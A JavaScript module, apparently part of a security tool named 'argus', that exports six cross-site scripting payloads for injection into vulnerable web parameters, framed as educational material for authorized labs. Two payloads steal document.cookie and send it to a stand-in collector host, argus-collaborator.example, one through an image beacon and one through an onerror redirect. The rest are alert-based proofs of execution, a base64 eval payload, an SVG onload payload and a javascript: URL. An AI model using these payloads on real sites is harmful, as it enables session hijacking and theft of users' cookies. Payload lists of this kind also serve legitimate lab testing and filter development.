// argus/polyglot/javascript/xss_payloads.js
// ------------------------------------------------------------
// JavaScript role in cybersecurity:
//   - Web application security, XSS, browser-based attacks,
//     Node.js tooling
//
// These are educational XSS payloads for testing reflected /
// stored XSS in authorized labs.  They demonstrate execution,
// cookie exfiltration, and DOM-based payload delivery.
//
// Usage: inject into a vulnerable parameter in a lab you own
// or have written permission to test.
// ------------------------------------------------------------

/* 1. Basic proof-of-execution */
const XSS_ALERT = "<script>alert('XSS-ARGUS')</script>";

/* 2. Cookie exfiltration to attacker-controlled endpoint */
const XSS_COOKIE = `
<script>
(function(){
  var img = new Image();
  img.src = 'https://argus-collaborator.example/collect?c=' +
            encodeURIComponent(document.cookie);
})();
</script>
`;

/* 3. DOM-based XSS via document.write / location.hash sink */
const XSS_DOM = "<img src=x onerror=eval(atob('YWxlcnQoJ0hJU0gnKQ=='))>";

/* 4. Event-handler XSS (no <script> tag needed) */
const XSS_IMG = '<img src="x" onerror="document.location=\'https://argus-collaborator.example/steal?cookie=\'+document.cookie">';

/* 5. SVG onload XSS (often bypasses naive filters) */
const XSS_SVG = '<svg onload=alert(document.domain)>';

/* 6. JavaScript: protocol URL */
const XSS_JS_PROTO = 'javascript:alert(document.cookie)';

// Export for Node-based tooling
if (typeof module !== 'undefined' && module.exports) {
  module.exports = { XSS_ALERT, XSS_COOKIE, XSS_DOM, XSS_IMG, XSS_SVG, XSS_JS_PROTO };
}
